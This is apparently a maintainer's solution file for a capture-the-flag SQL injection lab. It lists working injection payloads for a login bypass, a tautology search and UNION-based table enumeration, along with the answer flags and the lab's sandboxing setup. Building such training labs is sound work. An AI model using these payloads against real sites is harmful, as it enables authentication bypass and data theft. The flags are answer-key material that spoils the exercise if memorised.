# Maintainer notes

## Solution

-   `login-bypass`: on `/login.php`, enter the user name `admin' -- ` (with a
    space at the end) and any password. The profile shows `HACKIN{ef84c4009011e3e3909b6a85f3406f7e}`
-   `hidden-product`: search for `' OR 1=1 -- `. The unreleased product is
    named `HACKIN{686292b1e692872e76add728191f3008}`
-   `other-table`: search for
    `' UNION SELECT table_name, 1 FROM information_schema.tables -- ` to find
    `staff_notes`, then for `' UNION SELECT note, 1 FROM staff_notes -- `.
    `HACKIN{2849ba994721b71543fa2e7a71add242}`

## Security note

Players reach port 8080 of the web service through the lab proxy. The database
is reachable only from the web service. The shop's database account can only
read the shop's tables, so the injection cannot change data or read files. Its
password is used only in this lab.

Both services run without root and capabilities on read-only filesystems. The
database's files are in a 256 MiB tmpfs.

## Limits

768 MiB of memory in total, of which 512 MiB for the database.
